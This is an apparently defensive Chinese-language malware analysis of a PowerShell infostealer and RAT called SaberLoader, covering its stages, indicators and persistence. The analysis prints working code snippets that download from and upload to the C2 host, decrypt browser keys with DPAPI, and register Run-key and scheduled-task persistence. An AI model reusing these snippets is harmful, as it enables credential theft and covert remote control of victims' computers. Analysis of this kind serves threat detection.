# [sample] WinPS1_SaberLoader_2026Dec_SslipIo_ElectronCollector_71729e6e（SaberLoader / ghfarm 凭据窃取与远控 PowerShell 脚本：滥用 `sslip.io` 通配 DNS、DPAPI 解密浏览器密钥及驻留式 RAT 轮询）

* **攻击类型**：其他用户行为诱骗（Windows 明文 PowerShell 二阶段凭据窃密与持久远控载入器 / Infostealer + Polling RAT） · 脚本内部以 `Electron-loader`、`ghfarm collector` 及 `MSBuildHelper` / `MSBuildTask` 等开发工具命名作为后台伪装，滥用合法通配 DNS 服务 `sslip[.]io` 为裸 IP 提供 HTTPS 域名通信，全量采集 Chromium/Firefox 凭据与 DPAPI 主密钥、加密钱包、Discord/Telegram、Steam/Roblox 会话并落盘双重持久化后进入持续远控命令轮询
* **活跃时间与地区**：2026-12-05 首次捕获（原档案记录的 MalwareBazaar 收录时间） · 面向 Windows 桌面终端（脚本内含多处印度尼西亚语开发注释，如 `# hidup mandiri`、`# --- kunci DPAPI browser`、`# --- zip + kirim ---`） · 样本文件体积 `8,781` 字节（`198` 行未混淆明文 PowerShell）；原档案未披露具体感染规模与涉案金额
* **涉事软件与样本**：
  * **样本文件名与平台**：`71729e6e707ab0e4.ps1`（平台：Windows PowerShell 5.x 兼容明文脚本；无假密码输入框或前端钓鱼页面）
  * **内部自称与伪装标识**：头部注释 `# ghfarm collector — PS5 compatible`；标识符 `$rid = 'Electron-loader'`；共享密钥 `$key = 'xNkKRU-uALKd5DQ8yTts0cfJ'`；自定义 User-Agent `Mozilla/5.0 (Windows NT 10.0; Win64; x64) ghfarm`；持久化伪装为 `%APPDATA%\MSBuild<hash>\run.ps1`、`MSBuildHelper<hash>` 与 `MSBuildTask<hash>`
  * **恶意家族**：`SaberLoader`（本地样本代码自标 `ghfarm collector` / `Electron-loader`）
  * **C2 与外部侦察端点（已去活）**：主控通信基址 `hxxps://195[.]178[.]110[.]200[.]sslip[.]io`（接口包括 `/c/Electron-loader.ps1`、`/c/ingest/Electron-loader`、`/c/task/Electron-loader`、`/c/shot/Electron-loader`、`/c/out/Electron-loader`）；公网 IP 侦察端点 `hxxps://api[.]ipify[.]org?format=json`
  * **SHA-256**：`71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b`（归档包 SHA-256：`c6d21ef2773a60231b462946ab3bcde9976685ae0f3007991b52f7135315aecf`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SaberLoader_71729e6e707a_71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SaberLoader_71729e6e707ab0e4.ps1`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：隐藏窗口自我脱离重启与互斥锁单实例初始化

* **行为序列与强迫交互**：
  1. 本 `.ps1` 作为二阶段执行脚本启动后（依赖前置投递方式诱导用户或系统执行），首先设置 `$ErrorActionPreference = 'SilentlyContinue'` 并定义 `$rid = 'Electron-loader'` 与通配 DNS C2 地址 `hxxps://195[.]178[.]110[.]200[.]sslip[.]io`。
  2. 脚本检查环境变量 `$env:G_DET`：若尚未设置，则将其置为 `'1'`，在 `%TEMP%` 生成随机 6 位后缀文件名 `g_Electronloader_<6chars>.ps1`，通过 `iwr -useb "$host_/c/$rid.ps1" -OutFile $self` 重新拉取一份副本，随后以 `Start-Process powershell -ArgumentList '-NoP', '-Exec', 'Bypass', '-WindowStyle', 'Hidden', '-File', $self -WindowStyle Hidden` 在全隐藏窗口下派生独立子进程并立即退出父进程，脱离原始启动上下文。
  3. 隐藏子进程启动后注册全局互斥量 `Global\g_Electronloader`（等待 `2000` 毫秒）防止重复感染并发冲突，并在 `%TEMP%` 创建临时战利品工作目录 `g_<8hex>\loot`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的前端诱骗话术（脚本头部与持久化路径仅使用 `# ghfarm collector`、`Electron-loader` 与 `MSBuild` 等开发/构建类内部标识降低人工排查疑虑）。

#### 阶段 2：全量收集浏览器、DPAPI 主密钥、钱包与聊天/游戏会话

* **行为序列与强迫交互**：
  1. **Chromium 系浏览器数据复制**：遍历 Chrome、Edge、Brave、Opera、Vivaldi 与 Chromium 用户数据目录，拷贝根目录 `Local State` 及 `Default`、`Profile 1`–`Profile 3` 下的 `Login Data`、`Cookies`、`Network\Cookies`、`Web Data`、`History`、`Bookmarks`、`Preferences`，并利用 `Grab` 辅助函数（限制单文件 `< 20 MB`、每目录最多 `40` 个文件）采集各浏览器 `Local Storage\leveldb`。
  2. **实时调用 DPAPI 解密浏览器主密钥**：加载 `System.Security` 程序集，解析各 Chromium 浏览器 `Local State` 中的 `os_crypt.encrypted_key`，剥离前 5 字节 `DPAPI` 头部标志后直接调用当前用户上下文 `[System.Security.Cryptography.ProtectedData]::Unprotect($body, $null, 'CurrentUser')` 还原明文主密钥，汇集写入 `_keys\keys.json`。
  3. **Firefox、加密钱包、通讯工具、游戏与桌面文件收割**：继续抓取 Firefox `Profiles`、五类加密钱包目录（`Exodus\exodus.wallet`、`Electron Wallet`、`Programs\Exodus`、`Bitcoin`、`Ethereum`）、即时通讯令牌目录（`discord`、`discordcanary`、`Lightcord` 的 `leveldb` 及 `Telegram Desktop\tdata`）、游戏会话（`C:\Program Files (x86)\Steam\config`、`ssfn*` 授权文件、`RobloxCookies.dat`）以及用户桌面文件夹下符合条件的文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：主机侦察、双重持久化驻留与 `sslip.io` 打包外传

* **行为序列与强迫交互**：
  1. **宿主软硬件与杀软指纹探测**：通过 CIM/WMI 查询操作系统标题与版本（`Win32_OperatingSystem`）、CPU（`Win32_Processor`）、内存容量（`Win32_ComputerSystem`）、本地安装的安全软件名称（`root/SecurityCenter2` 下的 `AntiVirusProduct`），检测当前是否具备管理员角色，并请求 `hxxps://api[.]ipify[.]org?format=json` 获取受害者公网出口 IP。
  2. **注册表 Run 键与计划任务双重持久化**：在 `%APPDATA%` 下创建目录 `MSBuild<hash>` 并重新下载写入 `run.ps1`，随后同时写入当前用户启动项 `HKCU:\Software\Microsoft\Windows\CurrentVersion\Run\MSBuildHelper<hash>`，以及通过 `schtasks /Create /F /SC ONLOGON /TN MSBuildTask<hash>` 注册登录自启计划任务，命令均附带 `-NoP -Exec Bypass -WindowStyle Hidden`。
  3. **ZIP 打包与 HTTPS POST 外传**：调用 `Compress-Archive` 将 `$out\*` 打包为 `loot.zip`，Base64 编码后连同主机侦察信息 `meta` 封装为 JSON，使用伪装 User-Agent 向 `hxxps://195[.]178[.]110[.]200[.]sslip[.]io/c/ingest/Electron-loader` 发起 `POST` 上传，完成后清理临时工作目录 `$work`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：长期隐蔽远控（RAT）任务轮询与屏幕截图/命令回传

* **行为序列与强迫交互**：
  1. 初始窃密外传完成后，脚本生成 10 位随机设备标识 `$id`，进入最多 `8,000` 轮的远控命令轮询循环（每轮随机休眠 `7` 至 `14` 秒），持续向 `hxxps://195[.]178[.]110[.]200[.]sslip[.]io/c/task/Electron-loader` 拉取 JSON 指令。
  2. 远控循环原生支持四类操作分支：`__shot__`（加载 `System.Windows.Forms` 与 `System.Drawing` 通过 `CopyFromScreen` 截取主屏 PNG 并 Base64 上传至 `/c/shot/Electron-loader`）、`__update__`（从 `/c/Electron-loader.ps1` 拉取新版本覆盖自身 `$PSCommandPath`）、`__cmd__ *`（调用 `cmd /c` 执行系统命令）以及通用分支（直接 `Invoke-Expression` 执行任意 PowerShell 代码）。
  3. 命令执行输出上限截断为 `300,000` 字符后，以 `[{id}] {cmd}` 文本形式 `POST` 回传至 `/c/out/Electron-loader`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **明文可读架构与基础设施对抗设计**：
  * 全脚本长 `8,781` 字节（`198` 行），未使用 Base64 整段加密或混淆器，而是借助 `sslip[.]io` 公共通配 DNS 服务直接将裸 IP `195.178.110.200` 映射为合法可申请 TLS 证书的 HTTPS 域名 `195.178.110.200.sslip.io`，规避新建恶意域名的注册特征与明文 HTTP 审计。
  * 脚本代码夹杂多处印尼语注释（例如 `# hidup mandiri: relaunch tersembunyi lalu induk keluar`、`# --- kunci DPAPI browser (untuk dekripsi cookie/login) ---`），并伪装采用 `Electron-loader`、`MSBuildHelper`、`MSBuildTask` 等常见工程命名。
* **核心功能片段实证（隐藏脱离、DPAPI 解密、双持久化与 RAT 轮询）**：
```powershell
# 1. C2 配置与无父进程隐藏重启
$rid   = 'Electron-loader'
$host_ = 'https://195.178.110.200.sslip.io'
if (-not $env:G_DET) {
    $env:G_DET = '1'
    $suf = -join ((1..6) | ForEach-Object { [char](97 + (Get-Random -Maximum 26)) })
    $self = Join-Path $env:TEMP ('g_' + ($rid -replace '[^A-Za-z0-9]', '') + '_' + $suf + '.ps1')
    iwr -useb "$host_/c/$rid.ps1" -OutFile $self
    Start-Process powershell -ArgumentList '-NoP', '-Exec', 'Bypass', '-WindowStyle', 'Hidden', '-File', $self -WindowStyle Hidden
    exit
}

# 2. DPAPI 实时解密 Chromium os_crypt.encrypted_key
$raw = [Convert]::FromBase64String($ek)
$body = New-Object byte[] ($raw.Length - 5)
[Array]::Copy($raw, 5, $body, 0, $raw.Length - 5)
$plain = [System.Security.Cryptography.ProtectedData]::Unprotect($body, $null, 'CurrentUser')

# 3. 伪装 MSBuild 的 Run 键与计划任务双持久化
$dir = Join-Path $env:APPDATA ('MSBuild' + [math]::Abs($rid.GetHashCode()) % 100)
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name ('MSBuildHelper' + [math]::Abs($rid.GetHashCode()) % 100) -Value $cmd -Force
schtasks /Create /F /SC ONLOGON /TN ('MSBuildTask' + [math]::Abs($rid.GetHashCode()) % 100) /TR "$cmd" | Out-Null

# 4. 远控轮询（截屏 / 自更新 / cmd / IEX）
if ($t.cmd -eq '__shot__') { ... iwr -useb "$host_/c/shot/$rid" -Method Post ... }
if ($t.cmd -eq '__update__') { iwr -useb "$host_/c/$rid.ps1" -OutFile $PSCommandPath; continue }
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案基于本地归档实样 198 行完整脚本静态核验与原样本档案整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b/](https://bazaar.abuse.ch/sample/71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b/)（来源池：`MalwareBazaar_Live_2026`；原始交付名 `71729e6e707ab0e4.ps1`；归档 SHA-256：`c6d21ef2773a60231b462946ab3bcde9976685ae0f3007991b52f7135315aecf`）
  * **SHA-256**：`71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SaberLoader_71729e6e707a_71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SaberLoader_71729e6e707ab0e4.ps1`
  * **关联本地历史归档路径**：[71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.ps1](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/71729e6e707ab0e4/71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.ps1)；[71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/71729e6e707ab0e4f259fcb91e8720f615b6bb8869fb88b085f808ffea0f6a0b.zip)（解压密码：`infected`）
